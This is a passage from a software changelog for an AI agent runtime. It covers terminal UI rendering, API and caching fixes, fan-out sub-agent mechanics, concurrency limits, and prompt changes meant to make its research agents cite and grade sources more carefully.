  Command to the program at all. `F1` / `?` lists the full set.
- Added: markdown tables render as tables. `pulldown-cmark` hands a table over
  as a stream of cell events and the renderer ignored every one of them, so a
  table arrived as its cells run together on one line, with the columns, the
  header and the shape of it all gone. It is a framed grid now, columns sized
  to their content and squeezed to fit the pane widest-first, with `…` where a
  cell was cut. In an agent's output as much as in the editor's preview.
- Added: a ```mermaid``` flowchart is drawn as a diagram rather than printed as
  its own source with an errand attached ("install mermaid-cli"). Being able to
  see what connects to what is the whole point, so no two edges share a row:
  each leaves its box, turns onto a lane of its own, and turns down again over
  its target, with its label at the end of that lane. Where several edges leave
  one box the stem tees off rather than ending. A loop or a layer-skipping edge
  runs down a corridor beside the diagram and comes back in with a `◀`, falling
  back to being named underneath only when the pane is too narrow for one. A
  mermaid diagram that is not a flowchart still shows its source, because a
  wrong picture is worse than an honest listing.
- Added: a table button (`ctrl-t`) that asks how many columns and rows, and a
  diagram button (`ctrl-g`) that writes a small `flowchart TD` to edit rather
  than an empty fence. Both are on the toolbar, drawn in the colours the
  preview draws them in.
- Added: links are made through a popup with a `Text` and a `URL` field
  (`ctrl-k`), rather than by parking the cursor inside `[]()` and typing around
  the punctuation. A selection becomes the caption, so only the URL is left.
  It is also the only thing that can work in the preview, where there is no
  caret to park.
- Fixed: a rendered link showed its text and swallowed its destination, so
  there was no way to see where a link went without reading the markdown. The
  URL now follows the text, dim.
- Added: clicking in a long-form box puts the caret where you clicked.
- Added: a long-form box has two views. `Markdown` is what you are writing;
  `Preview` is how it will read, rendered by the same code that draws an agent's
  output in the run view, so the two cannot disagree. `ctrl-p` switches, and so
  does the switch on the toolbar, which is one button that says which view you
  are in and flips it, and keeps its width when its label changes so the
  buttons beside it do not jump. Which view you prefer
  is remembered in `ui-state.json`, so every box opens in it and so does the
  next session. The preview is not read-only: typing goes into the document
  underneath and the rendering re-runs as you type, so markup resolves the
  moment it is well formed. A rendered document has nowhere to put a caret, so
  the strip along the bottom of the box carries the line you are on as
  markdown, and the preview follows it as you move.
- Added: the markdown renderer reads `<u>…</u>` and underlines it, in an
  agent's output as well as in the editor's preview. Markdown has no underline
  of its own, and this is the tag every other renderer takes for one. No other
  HTML tag is read; they stay ignored as before.
- Changed: in a long-form box, `ctrl-b`, `ctrl-d`, `ctrl-e`, `ctrl-k`, `ctrl-l`,
  `ctrl-o` and `ctrl-u` now format rather than doing what the textarea's
  built-in emacs bindings did (back a character, delete forward, end of line,
  delete to end of line, undo). The arrow, Delete and End keys do all of those,
  and undo moved to `ctrl-z`, which is what a person reaches for and what the
  agent editor underneath already used.
- Changed: in the agent editor's prompt overlay, "open this prompt in `$EDITOR`"
  moved from `Ctrl-E` to `F2`, and `F1` now opens the help there (`?` types a
  question mark inside a prompt, which is why it cannot). `Ctrl-E` is inline
  code in that overlay like it is in every other long-form box: one chord
  meaning two things depending on which box you are in is worse than moving the
  rarer of the two.
- Changed: the API speaks one status vocabulary. `agent_status` on the WebSocket
  carried the engine's own words - `idle` and `active` for a run that is going,
  `waiting` for one parked - while every REST route carried the run's:
  `running`, `waiting_input`. Same field, same fact, four words apart, with the
  mapping between them living in the daemon and nowhere in the API, so each
  client re-derived it or guessed. One console's copy normalized the engine's
  three words to nothing, which meant a status frame could not move a run there
  for months; a periodic re-read kept supplying the right answer, until the
  console started trusting the socket for a beat and a parent parked on its
  workers sat on "working" indefinitely. The translation now happens once, on
  the way out of the server. Two older spellings go with it:
  `GET /api/agents/{id}/result` and the two tree routes rendered a status for a
  human reader, so they said `WaitingInput` where the run said `waiting_input`.
  Breaking for a client matching on the old words, and announced as
  `events.run_status` so a console can tell which vocabulary it is being sent
  rather than sniffing the strings.
- Changed: a region's `kind` in a context snapshot is spelled the way the
  blueprint spells it. A `sliding_window` region was written as `sliding` and a
  `compact_history` as `history`, which is the same hazard one level down: a
  console reading a snapshot and a console reading a blueprint disagreed about
  what one region was. Announced as `context.region_kinds`. Snapshots already on
  disk keep the old two words, so anything rendering a kind should accept both;
  the dashboard does.

- Fixed: an Anthropic model reached through OpenRouter can cache its prompt
  again. System blocks - the stage prompt and the pinned context regions, which
  are the stable and by far the largest part of a request - were sent as plain
  strings, so nothing marked them and nothing was cacheable. Two research runs
  read **zero** tokens from cache across 2.9M and 5.9M input tokens. DeepSeek hid
  this for as long as it was the model in the OpenRouter slot, because it caches
  server-side with no markers at all and reported hits regardless. Which blocks
  to mark is the Anthropic provider's existing choice rather than a second
  implementation, so a marker still never lands on content that changes every
  turn.
- Fixed: a cache marker no longer lands on content that changes every turn.
  Assembly sorts `stable` blocks ahead of `grows`, the marker test asked only
  whether a block itself held still, and the selection then kept the *last*
  candidates - so on a real research-agent block list both markers went to
  `sources_index` and `raw_findings`, appended to on nearly every turn, while
  the two genuinely stable blocks went unmarked. Every entry was invalid before
  it could be read. A marker now has to have a whole prefix that holds still,
  and the deepest such point is always claimed first; remaining budget still
  goes deeper, where it pays on a turn that appended nothing. This is the direct
  Anthropic path as much as the gateway one.
- Fixed: `cache_write_tokens` was hardcoded to zero for every OpenAI-compatible
  provider, so a run that paid the 1.25x write premium recorded none of it and
  its token accounting understated what it cost. OpenRouter reports the figure
  and it is now read, in the streaming and non-streaming paths alike.
- Added: the terminal UIs remember the choices you have already made, in one
  `ui-state.json` under the data directory rather than each surface inventing
  its own answer. `lev setup` no longer re-proposes an MCP server or a bundled
  blueprint you turned down: it is still listed, so you can change your mind,
  but it is not pre-selected and finishing the wizard again will not quietly
  bring it in. Only refusals are kept, and only from a run you finished -
  accepting needs no memory, since the server lands in your config and the
  blueprint on disk. A blueprint's refusal is recorded against the version that
  was offered, so a newer one is a fresh offer rather than something an old "no
  thanks" hides. The dashboard joins it with three more: the sort order `s`
  cycles, the agent the new-run screen opens on (whichever you last launched),
  and how each run's Context view was left folded - per run, since folding
  `conversation` on one says nothing about another, and dropped when that run is
  deleted or put back to its defaults.
- Changed: nothing transient or consequential is remembered, deliberately. A
  filter, a search and the run marks are gone when you come back, because
  reopening with yesterday's filter silently applied is a bug rather than a
  convenience; and unattended (`Ctrl-Y`) stays off every time the new-run screen
  opens, because a setting that runs tools without asking is the last one
  anybody should inherit from last week out of sight.

- Fixed: the bundled agents' OpenRouter entry named a much cheaper model than
  the rest of their list, so `default_provider = "openrouter"` quietly meant "run
  every stage on the cheapest model this blueprint mentions". OpenRouter is a
  gateway rather than a model family and serves the same models the other entries
  name, so each blueprint's OpenRouter slot now names its own first choice -
  `anthropic/claude-sonnet-5` where the first entry is `claude-sonnet-5` on
  Anthropic, `anthropic/claude-opus-5` where it is `claude-opus-5`. Preferring
  the gateway now changes who bills you and nothing else. Seven blueprints,
  forty-nine stages.
- Added: `anthropic/claude-sonnet-5` and `anthropic/claude-opus-5` to the
  OpenRouter model catalog, so `lev models list` shows them and their
  capabilities are the direct entries' rather than the defaults an unlisted model
  would get - `supports_temperature = false` in particular, which defaults the
  other way.
- Fixed: the MCP handshake deadline is settable, so a stalled CI runner stops
  failing the suite. `MCPClient::connect` gave the `initialize` handshake a
  hardcoded 30 seconds - the right answer to "how long should a person's agent
  startup hang on a broken server", and the wrong one for a test, whose clock
  belongs to a build machine. On 2026-08-21 a `windows-latest` job stopped
  executing for 159 seconds (zero tests completed; the binary took 241s against
  a normal 40s) with all four subprocess-spawning MCP tests in flight, and the
  one carrying this deadline was the only casualty - its panic reported the
  instant the process was scheduled again, about a Python stub that had never
  been given a chance to answer. Production keeps the 30s; the tests pass five
  minutes, bounded so a genuinely wedged server still fails rather than hanging
  CI.
- Fixed: Ollama no longer registers as a usable provider when nothing is
  listening for it. Every other provider registers only when it has an API key;
  Ollama needs none, so it registered unconditionally and an install with no
  local server still advertised a working provider. That is the reason
  `default_provider` promotes its own entries to the front of a stage's model
  list, which in turn is why an install with keys for four providers could send
  every stage to the fallback its blueprint listed fourth.
- Fixed: `lev doctor` no longer reports that a configured `default_provider`
  with no `default_model` "is never chosen". That is true only of doctor's own
  check, which resolves no blueprint. A real run promotes every entry on that
  provider to the front, so the setting decides where every stage goes. The note
  now says both, because reading the old one during an investigation of a
  downgraded run sent it in the wrong direction.
- Added: `lev validate` prints the model each stage would actually use on this
  machine, and the blueprint's own order underneath when the two differ. A
  config line could silently move every stage onto a fallback model, and the
  only evidence was in a finished run's metadata.
- Changed: the provider docs described `default_provider` on its own as buying
  nothing. It buys the whole ordering. They now also say what `default_model`
  costs: a blueprint chooses per stage on purpose, and pinning one model
  flattens that, so cheap stages start paying top-tier prices while the stage
  that decides things loses the model its author picked for it.
- Added: the run list's folds outlive the dashboard. Folding four finished
  fan-outs to see the two live ones is a decision, and having to make it again
  every time you open `lev dash` is the feature failing to be one. They are kept
  in `ui-state.json` under the data directory, beside the agent editor's
  canvas arrangements, and written on the keystroke that makes them rather than
  on the way out - a dashboard is usually closed by whatever closes the
  terminal, so "save on quit" is a save that often never happens. A list still
  starts fully expanded until you fold something. A fold whose run is deleted is
  forgotten, but only once the dashboard can actually see a run list: an empty
  one is also what the first tick and an unreadable runs directory look like,
  and pruning against that would wipe every remembered fold on startup.
- Fixed: a research agent no longer concludes that something is missing because a
  page it read did not mention it. An overnight run investigating an agent runtime
  fetched the project's landing page, never opened the docs tree linked in the nav
  of the very HTML it received, and then marked OpenTelemetry, MCP, provider
  abstraction, sub-agents, scriptable tools and human-in-the-loop as absent - each
  one has its own documentation page. It proposed building them as priority work.
  Absence is now a claim that needs its own evidence: search the subject's own
  docs for the thing by name, and if you cannot, write "not found in <what you
  read>" rather than "does not have it".
- Changed: a front page is not the source. When a research agent fetches a landing
  page, a repository root or a product site, it reads the navigation and follows
  what bears on the question before concluding anything. A project's own docs and
  its own source outrank every write-up about it.
- Fixed: `wide-researcher`'s survey prompt had a sentence cut in half by the
  coverage check added in the previous release.
- Added: `POST /api/fs/dirs` makes one directory, so the console's folder
  picker can offer the "New Folder" a browser cannot get from a native dialog.
  `GET /api/fs/dirs` let somebody choose an agent workdir without typing a path
  blind, but there was no way to make one: noticing the folder you wanted did
  not exist meant leaving the console, opening a terminal on the serving
  machine, `mkdir`, and coming back. The body names the parent and one new
  segment separately, so the `--workdir-root` check runs on ground the caller
  has already proved it can list and a `name` carrying separators is malformed
  input rather than something the fence has to catch. Every other guard mirrors
  the listing route, an existing target is a `409` rather than a silent success,
  and it is announced as `fs.mkdir` so one console can tell which daemons have
  it.
- Added: the dashboard's sub-agent tree folds. `←` folds the selected run's
  workers away and `→` puts them back; on a run without any, `←` moves up to its
  parent and `→` down into the first worker. A foldable row wears a `▸`/`▾`
  arrow, a folded one says how many runs it is hiding, and the help bar offers
  the keys only when there is a tree to work. Folds are keyed by run, so they
  survive sorting, filtering and new rows, and folding the run you were inside
  leaves the highlight on the fold rather than at the top of the list.
- Added: the dashboard answers the mouse. Click a run to select it and again to
  open it, click its `▸`/`▾` arrow to fold its workers, click a stage tab or one
  of the content pane's `[l]` / `[o]` / `[c]` chips to switch to it, click a row
  of the Context tree to fold or unfold it, click the log panel to move the keys
  there. Every renderer registers what it drew and where, so a click acts on
  what is under the pointer rather than on a position derived twice. Drag still
  selects text and copies it on release.
- Fixed: a finished run's last transition no longer animates on the stage graph.
  The pulse means "the run is travelling this path", and it kept running into
  the final stage of a run that had completed, errored or been cancelled. A run
  that is merely parked keeps it: it has not finished, and the pulse is what
  says where it stopped.
- Added: `deep-researcher` and `wide-researcher` can ask a clarifying question
  before they commit the run to a reading of the task. Granted only on the first
  stage, where a wrong reading costs everything downstream; an unattended run is
  never offered the tools at all (the resolver drops a blocking tool when nobody
  is watching), so it costs `--yolo` nothing and cannot hang it.
- Changed: credibility is about what a source IS, not how authoritative it
  sounds. Only the primary artifact - the paper, spec, model card, official docs,
  registry or leaderboard - can be high for a factual claim about that artifact,
  and a number appearing in exactly one roundup with nothing corroborating it is
  low. A run recommending local models graded an SEO listicle `high` and rested
  every VRAM figure on it.
- Changed: a "which one should I use" question has an authoritative index too,
  even when it names none. Searching the question as asked returns roundups; the
  research agents are now told to go to the model cards, the leaderboard or the
  vendor's docs for anything they will state as a number. The same run fetched
  ten sources and not one was a model card.
- Changed: a qualifier travels with the claim it qualifies. The same run carried
  "yes, with offload" and "~22 tok/s" in its comparison table and dropped both
  from the recommendation - the one place the tradeoff mattered.
- Changed: the research agents check their own coverage before they hand off and
  the analysis stage can send them back for it. The question both ask is the same
  one: for every figure the report will state, is there a source that measured
  it, or only pages repeating it? A number that lives only in roundups sends the
  run back to fetch the artifact. Re-running the weakest run we had on the old
  prompts turned ten SEO listicles with four graded `high` into twenty sources
  where every `high` is a model card, a vendor's own docs or a leaderboard, and
  every roundup sits at `medium`. It costs roughly twice the tool calls.

- Fixed: a `required` region an earlier stage gave up on and a later stage filled
  is no longer reported as missing. The flag recorded a moment and consumers read
  it as a present-tense fact, so a `deep-researcher` run that abandoned
  `sources_index` in `gather`, had `analyze` write it, and finished with a
  fifty-citation bibliography still warned that later stages had worked from an
  artifact that was never written. The moment stays in the log; the flag now
  answers "what is actually missing", checked at every stage boundary.
- Changed: the research agents are told to append each bibliography line in the
  same turn they read the source, and that writing the bibliography into their
  reply does not count - it has to be a `context_append` call. One run in three
  fetched twenty sources, wrote the whole bibliography out as prose at the end of
  `gather`, and left `sources_index` empty; the region is what the next stage
  reads, not the message.
- Fixed: a `mode = "fan_out"` stage's own call is delivered as a stage fan-out
  again, so `results_region` and `merge_stage` mean something. Making the stage
  grant the `fan_out` tool left every call looking like a tool call, and the
  stage door was wired to the tool exit: a live `deep-researcher` fan-out put
  three workers' findings into `conversation` as a tool result and resumed the
  split stage, instead of writing `sub_findings` and moving on to `analyze`. The
  run then ended with nothing. `FanOutOrigin::Stage` had become unreachable
  outside the tests that built it by hand, which is why nothing caught it.
- Fixed: a fan-out stage no longer has two budgets fighting over the same loop.
  `max_attempts` bounds how many times the stage is asked to call `fan_out`;
  `max_iterations` was also counting those asks, and firing first. A live
  `deep-researcher` run spent three of `investigate`'s four iterations answering
  in prose, called `fan_out` on the fourth, and three workers then researched for
  thirteen minutes - all of which was discarded, because the stage was already at
  its cap when they came back. `lev validate` has always held that a fan_out
  stage needs no `max_iterations`; the runtime was enforcing one anyway, and now
  does not.
- Changed: `api_version` on `GET /api/config` is this build's own version rather
  than a hand-maintained literal. It was held equal to the OpenAPI spec by a test
  and to the crates by nobody, so the two agreed only because somebody had last
  typed the same string into both - and `cargo xtask version` wrote neither. The
  first release after any bump would have served a version naming a build it was
  not, silently, with the suite green. `cargo xtask version` now rewrites the
  spec's `info.version` too, so the existing test guards the release instead of
  just the document. It moves on every release now, including ones no client can
  observe; `capabilities` is still what a client should feature-detect on.
- Added: a run's rename now reaches a websocket subscriber. A run is created
  untitled and named a moment later, once a model has shortened its prompt into
  a title, and nothing on the wire said so - a console showed the prompt's first
  line until an unrelated re-read or the next thirty-second poll replaced it,
  which is the window where somebody is actually looking at the run they just
  started. There is a `run_renamed` frame for the moment, and `title` on every
  `agent_status` frame after it so a client that connected or reconnected in
  between reads the name off the next status instead of fetching the run.
  Announced as the `events.title` capability, so a console can drop that poll
  where the daemon has it and keep it where it does not.
- Changed: the research agents cite with linked markers - `[[n]](<url>)`, which
  renders as `[n]` and clicks through to the source - so checking a claim no
  longer means scrolling to the bibliography and pasting a URL by hand. A source
  with a local path instead of a URL stays a bare `[n]`.
- Fixed: `wide-researcher` never asked for a bibliography section, so one run
  produced a source table of titles and credibility grades with no URLs at all -
  for a task whose whole point was a reading list. It now asks for the numbered
  bibliography from `sources_index` with the URL on every line, as
  `deep-researcher` already did.
- Fixed: `deep-researcher` and `wide-researcher` never told their merge stage
  where the fan-out results land. The workers' findings sat in a pinned region
  the stage had not been pointed at, so it went looking for files named after the
  work items - the same shape as the region-as-a-path misfire, one layer up. Both
  now name the region and say plainly that the findings are not files.
- Fixed: `researcher` was told to write its report and not where, so workers
  invented plausible absolute paths (`/research/...`, `/home/user/output/...`)
  that the workspace guard refused, losing the artifact. It now asks for a plain
  relative filename and says the findings reach the caller either way.
- Changed: a claim about something a task names only as a comparison is graded on
  what that run actually read about it. Two mirrored runs - one researching
  GLP-1s "like creatine", one researching creatine "like Ozempic" - agreed on the
  substance, but the creatine run sourced a GLP-1 trial figure to a supplement
  blog and graded it HIGH, while the run that read the trials reported a
  different number and flagged the disagreement.
- Changed: `read_file` on a directory now names `list_dir` instead of returning
  the raw OS error. `read_file(".")` was the single most common failed tool call
  across four research runs, and "Is a directory (os error 21)" names the problem
  without naming the fix.

- Added: `fan_out`, a tool any stage can grant to run many sub-agents at once and
  get their results back together. There were two ways to start sub-agents and
  they shared nothing: `spawn_agent` was a tool an agent called mid-work, while
  a fan-out was a whole stage whose raw text output the runtime parsed into a
  work-item list. There is now one engine with two doors into it - the tool, and
  `mode = "fan_out"` as sugar that grants it and transitions to `merge_stage`
  when it returns. Both park the parent the same way, so both survive a daemon
  restart, which only the stage did before. A fan-out started by a tool call
  comes back as that call's result and is routed by the stage's `tool_routing`
  like anything else, so where the report lands - a region, the conversation, or
  nowhere - is a blueprint decision rather than a fan-out feature.
- Removed: the free-text split. A fan-out stage's answer used to be prose that
  the runtime scraped a JSON array out of, with a correction loop, a tolerant
  parser and a degradation path behind it. All of that is gone: the stage calls
  the tool, and a model that will not is nudged a bounded number of times and
  then let through, the same shape a missing `submit_output` already had. The
  short-lived `submit_work_items` tool is gone with it - it was a second tool
  for the same act.
- Changed: `splits_degraded` now counts fan-out stages that started no workers,
  and is visible rather than only present in `meta.json`. `lev ps` renders such
  a run as `complete (fan-out empty)` beside the existing `(no output)`, and the
  serve API carries the count next to `empty_output`. A merge stage running on
  nothing and one running on a genuinely empty fan-out are indistinguishable
  from the far side; this is what tells them apart.
- Changed: the five bundled fan-out agents ask for a `fan_out` call rather than
  a JSON array, and `spawn_agent` is documented for the first time.
- Added: `max_attempts` on a `fan_out` stage - how many times it is asked again
  when it ends without having called the tool, before it is let through without
  workers. Defaults to 3, as it was fixed at before. Raise it for a small or
  local model that needs more than a nudge; `0` lets the stage through on its
  first refusal, for a blueprint where an empty fan-out is an acceptable outcome
  and the retries are not worth their prompts. Deliberately separate from
  `max_revisits`: each retry re-sends the whole stage context, so borrowing a
  routing budget for this one quietly multiplies an inference bill.
- Changed: `lev validate`'s `fanout-no-escape` now warns only where the risk is
  still real - `on_worker_failure = "fail_all"` with no `error` or `dead_end`
  edge, where one flaky worker ends the run with nowhere to go. The default
  policy merges what succeeded and is no longer nagged about an escape it does
  not need.

- Fixed: a runtime-detected failure no longer ends a run that declared a
  recovery stage. A fan-out split that could not be parsed, a routing call that
  failed or answered with a stage that does not exist, `on_worker_failure =
  "fail_all"`, a lost workspace and a wedged run all wrote a terminal status
  directly, which `resolve_transition` then skipped, so the `error` edge the
  author wrote was never consulted. Every one of them now goes through the
  stage's transition, and an errored stage falls back to a `dead_end` edge when
  it has no `error` edge, matching the fallback that already ran the other way.
  A `deep-researcher` run died of this with its four workers finished, its
  analysis written, three stages still pending and an `error_recovery` stage
  sitting unused in its graph.
- Fixed: a fan-out split is never terminal. After its corrections are spent it
  takes the stage's `error` edge, then its `dead_end` edge, and failing both an
  empty fan-out into the merge stage, with the reason written into
  `error_report` and counted in the new `splits_degraded` run flag. By the time
  a split runs, the parent has usually done most of the work; ending the run
  throws all of it away.
- Fixed: a fan-out split's correction budget is per split rather than per run.
  `SplitAttempts` was never cleared, so a stage whose first split needed one
  correction got a single correction the next time it split, and a stage
  entered twice could fail on its second answer.
- Added: `submit_work_items`, the tool a `fan_out` stage's split answers with.
  Every fan-out stage is offered it regardless of its `available_tools`. The
  split was the one structured answer the framework asked for in prose and then
  scraped a JSON array out of; free text remains the fallback, because a
  blueprint picks its own model per stage. Its description says the thing a
  split most needed to be told and had nowhere to read: an empty `items` array
  is a real answer, and the run moves on to the merge stage.
- Changed: a fan-out stage entered more than once is told which round it is on
  and which work items already came back, and is asked for only what is still
  unanswered. The prompt was previously byte for byte the one the model had
  already answered, over a context holding the first round's findings and the
  analysis built on them - so the model replied that the research was finished,
  which was true and was not a list of work items. A first entry is unchanged.
- Changed: the free-text split parser takes the near misses instead of spending
  a correction on each: an `{"items": [...]}` envelope, a single bare object, a
  plain array of question strings, and a fenced block in preference to the
  first-bracket-to-last-bracket scan (one `[6]` in a bibliography was enough to
  slice from the wrong place). It also strips text-protocol tool-call markup,
  which some models emit as prose.
- Added: `lev validate` warns (`fanout-no-escape`) about a `fan_out` stage with
  no `error` and no `dead_end` transition, since that is the blueprint shape
  where an unusable split degrades silently.

- Fixed: `web_fetch` now retries a transport failure instead of losing the page
  on the first one. A single `send()` was the whole story, so one dropped
  connection or protocol fault ended that source permanently, and the
  diagnostic the agent read said "the page may be too large (>1MB) or the
  request was blocked" for every cause alike. An agent told the wrong reason
  picks the wrong recovery, and one told "blocked" concludes the source is
  unreachable and writes the citation from memory. That is how a research run
  came to cite fifteen sources while having opened only eight of them, with a
  credibility grade on each of the seven it never read. Transient failures now
  get two more attempts, an HTTP/2 protocol fault pins the retry to an
  HTTP/1.1-only client (a per-request version hint does not help, because ALPN
  settles the protocol during the TLS handshake), and the message names what
  actually happened and says outright that the fetch did not read the page.
- Added: `[limits] script_http_max_per_host` (default `4`, `0` for unbounded)
  and `[limits] script_http_timeout_secs` (default `30`). Nothing previously
  bounded how many script-tool requests a run could aim at one origin: a
  research stage batches six fetches, a fan-out multiplies that by the worker
  count, and the result is most of two hundred simultaneous connections to a
  single host. That reads as an attack, and the origin that answered such a
  burst by failing every HTTP/2 stream is the same one whose pages the run then
  cited without reading. Batching is unaffected; only requests sharing a host
  stagger.
- Changed: the batch-tool hint now names web searches and fetches, and says
  that a batch runs in parallel. It previously listed only file and shell work,
  so the agents doing the most fetching were the ones it spoke to least. The
  three research blueprints say the same in their own words. Tool batches
  already ran in parallel; what this buys is fewer, larger batches, and turns
  are where a research run actually spends its wall clock.

- Fixed: a Rhai script no longer builds a malformed request body when the
  prompt contains an invisible character. Rhai's own standard library registers
  `to_json(&mut Map)`, and an object map is exactly what a provider script
  passes, so that more specific signature beat Leviath's serde encoder and every
  request body went through Rhai's hand-rolled formatter instead. That formatter
  writes strings with Rust's `Debug`, which spells a narrow no-break space
  `\u{202f}`. JSON has no such escape, so a single invisible character anywhere
  in the prompt made the whole request unparseable and the API answered `HTTP
  400 ... invalid escape at line 1 column N`. The failure looked like a provider
  outage rather than a client bug: runs worked for several turns, then every one
  of them died at once, parent and fan-out workers together, as soon as a model
  reply or a fetched page carried a narrow no-break space, a zero-width space, a
  BOM, a bidi mark or a stray control byte. Printable characters were unaffected,
  which is why quotes, dashes and box glyphs had passed for months. Both script
  engines now register the encoder for an object map explicitly, so `to_json`
  means serde in a provider script and in a tool script alike.
- Fixed: `web_fetch` no longer returns a page of replacement characters when a
  server answers compressed. The HTTP stack was built without `gzip`, `brotli`
  and `zstd`, so it advertised no encoding, and a server that compressed anyway
  had its bytes decoded lossily into mojibake that reached the model as though
  it were the article. The three decoders are enabled, and a body that still
  decodes mostly to replacement characters is refused with a message that says
  so rather than handed on. The declared-content-type check was already there;
  this catches the case that declares `text/html` and is not text.

- Fixed: a run's `--model` override now covers fan-out workers and sub-agents,
  not just the parent blueprint. Both spawn paths passed `model: None` while
  carrying every other field of the parent down - workdir, `--yolo`,
  `--no-seed-commands`, the requested output shape - so
  `lev run deep-researcher --model cerebras/gpt-oss-120b` sent the parent's
  stages to Cerebras and all thirty workers to whatever the worker blueprint
  listed. That is the large majority of a run's spend landing on providers the
  operator explicitly overrode away from, with no warning and no log line, and
  it made benchmarking a provider this way report a number that was mostly not
  about that provider. `providers.md` called the override absolute already
  ("overrides everything"); it now is. A run that names no model leaves every
  child resolving against its own blueprint exactly as before.

- Fixed: `GET /api/models` now reports a Rhai script provider's models, so The
  Lair offers them on the new-run page, in the agent editor and in settings.
  `ProviderRegistry::provider_names()` returns natively registered providers
  only and the script layer is reachable through `get()`, so an enumeration
  built on it skipped script providers entirely - the same defect fixed for
  `lev models list --provider` in the previous release, in a sibling surface.
  The registry now answers `resolvable_names()` for callers that are
  enumerating, and both the API path and `lev models list --remote` use it.
  Until now the provider showed under Custom Gateways while none of its models
  existed anywhere.

- Fixed: `lev serve` no longer answers `GET /api/config` from a snapshot taken
  at start-up. An edit saved through `PUT /api/config` was written to disk and
  never read back, so reloading the page showed the old value and the save read
  as lost; an edit made anywhere else was invisible for the life of the process,
  and since `lev serve` is a separate process from `lev daemon`, restarting the
  daemon did not help. Every handler now reads the file through the same
  mtime-checked reloader the daemon uses, so a change - from this API or from
  outside - is visible to the next request.

- Fixed: `[model_providers.<name>]` is now as hot as the `.rhai` file it
  configures. A provider script has always been re-read when its file changes,
  but the table feeding its `initialize(config)` was captured at daemon boot, so
  editing the script's code took effect on the next run while editing the config
  it receives silently did nothing until `lev daemon restart`. Setting a
  `base_url` and watching it have no effect was indistinguishable from having
  typed the key wrong. The layer now reads that config on every load, and its
  compiled-script cache is invalidated by a config change as well as by the
  file's mtime. `[model_capabilities]`, `request_timeout_secs` and `[security]
  allow_env_vars` reload with it; the shared HTTP client still does not, since
  it holds a connection pool.

- Fixed: a network blip no longer ends a run. `Response::json` does two things -
  read the body off the socket, then parse it - and every provider mapped both
  failures to "invalid response", which the retry policy treats as permanent. So
  a dead socket got no retry, no failover and no circuit-breaker record: it went
  straight to the terminal error arm and took the run's work with it. Measured on
  a laptop that slept for 31 minutes and woke onto a different network: three
  runs with 35-38 iterations of completed work each died with `Invalid response:
  error decoding response body` twenty seconds after the lid opened, and a fourth
  died the same way on an ordinary blip with no sleep involved. A body that never
  finished arriving is now reported as the transport failure it is - retried,
  counted against the provider, eligible for failover - while bytes that arrived
  and did not fit the schema stay permanent. If the provider still cannot be
  reached once the retries are spent, the run parks with a remedy instead of
  failing, so `lev resume` gets the work back.

- Fixed: a paused run is no longer walked forward, or killed, by the inference
  that was already in flight when it paused. Pause lets the outstanding step
  finish, but its result was applied unconditionally: a success carried the run
  on through its tool calls and stage transitions while it still displayed
  `paused`, and a failure overwrote the pause with an error and discarded the
  run. The outcome is now held and replayed on resume, so the response you have
  already paid for is used rather than thrown away. Relatedly, a paused run with
  a call still outstanding is no longer paged out of memory while it waits: an
  in-flight inference is a live continuation like a blocked prompt, and parking
  the run meant the answer arrived at a despawned entity and was dropped, so the
  resume quietly paid for the same turn twice.

- Fixed: pausing a fan-out parent now pauses the runs that are actually working.
  A parent waiting on its children is not itself pausable - the merge poll reads
  that status - so the request was refused while every child carried on. Pause
  and resume now walk the whole sub-agent tree, as cancel already did, and a
  paused fan-out stops starting the next queued worker instead of immediately
  replacing the children it just paused. Resuming the parent releases them all.
  `lev pause`/`lev resume`, the REST endpoints and the dashboard's `p`/`r` keys
  all go through it.

- Fixed: an inference-pool limit of `0` no longer parks every affected run for
  the life of the daemon. Waiting for a full pool is ordinary backpressure and
  is deliberately never failed or reported, so a pool of nothing was a wedge
  with nothing said about it - and the schema's `minimum: 1` had nothing
  enforcing it, since config values are not validated against the schema at run
  time. `[limits] max_concurrent_inferences` and both of its per-model and
  per-provider tables now read a `0` as `1` and say so in the log, matching the
  tool lane, which has always clamped its own width. To lift a limit, delete
  the key.

- Fixed: `lev models list --provider <name>` now reaches a Rhai script
  provider. `ProviderRegistry::provider_names()` enumerates natively registered
  providers only, and the script layer is consulted by `get()`, never by that -
  so the one command `rhai-providers.md` prescribes for smoke-testing a
  provider script answered "No models available." for a working provider and a
  syntactically broken one alike. A `--provider` naming neither a registered
  provider nor a row in the built-in table is now loaded through the script
  layer and asked for its catalog, with or without `--remote` (a script names
  its models at run time, so there is nothing local to read). A script that
  will not load, and an error raised by its `list_models`, each now **fail the
  command** rather than being folded into an empty table under an exit code of
  0, so it works as the CI gate the docs send you to it for. A `--provider` the
  built-in table knows but this install has no credential for is still an empty
  table and still exits 0. `lev doctor --help` and the CLI reference no longer
  say a script provider cannot be listed.

- Added: `[limits.max_concurrent_inferences_by_provider]` caps in-flight
  requests to one provider across every model it serves, and
  `[limits.max_concurrent_inferences_by_model]` overrides the global cap for one
  model id. `[limits] max_concurrent_inferences` was the only concurrency knob
  and it applied to every model's pool, so bounding spend on one metered
  provider also throttled Anthropic and OpenAI on the same machine - while
  `configuration.md` and `engine.md` both described a per-model pool entry that
  had no configuration surface at all. The provider cap is a second, coarser
  pool in front of the per-model one: a request takes a slot in both and holds
  both until it finishes. A provider nobody caps has no pool of its own, so
  nothing an existing install runs is bounded any more tightly than before.
  The daemon's health reading carries provider-pool occupancy alongside the
  model pools (`lev ps --json` under `health`, and the lane heartbeat in the
  log), because a run parked on a full provider pool sees every model pool with
  room in it.

- Fixed: a WebSocket subscriber that drops a single pong is no longer
  disconnected. The server's liveness check had no deadline of its own - a ping
  left unanswered by the time the *next* ping was due meant a dead peer, so at
  the 20-second cadence one lost packet or one tab that resumed a moment late
  cost the client its stream. The pong deadline is now its own value (60
  seconds, three cadences), so a peer gets three chances to answer, and the
  test that covers a ponging client no longer has to win a 60 ms round trip on
  a loaded CI runner to pass.

- Fixed: agents no longer waste turns calling `read_file` on a context region.
  A stage that routes tool output into a region left a pointer in the
  conversation ending "read that region for the full result" - an instruction
  with no tool behind it, since the region is rendered into the system prompt
  already and most stages that route did not grant `context_read`. Models did
  the only thing left and aimed `read_file` at the region name. Across 152 local
  runs, 168 of 299 `read_file` calls failed and 90 of those were a region name
  where a path belongs, spread over 32 of the 46 runs that used the tool; one
  run spent five turns on five spellings of `raw_findings` across three stages
  and finished reporting that it had found nothing. The pointer now names the
  heading the region is rendered under and says no tool call is needed, a path
  tool aimed at a region says so in its error (as does one handed a directory
  instead of a file), every bundled stage that routes and reads files grants
  `context_read`, and `lev validate` warns
  (`routing-without-region-read`) when a blueprint has the shape that caused it.
- Fixed: a routed tool result that does not fit its region is no longer
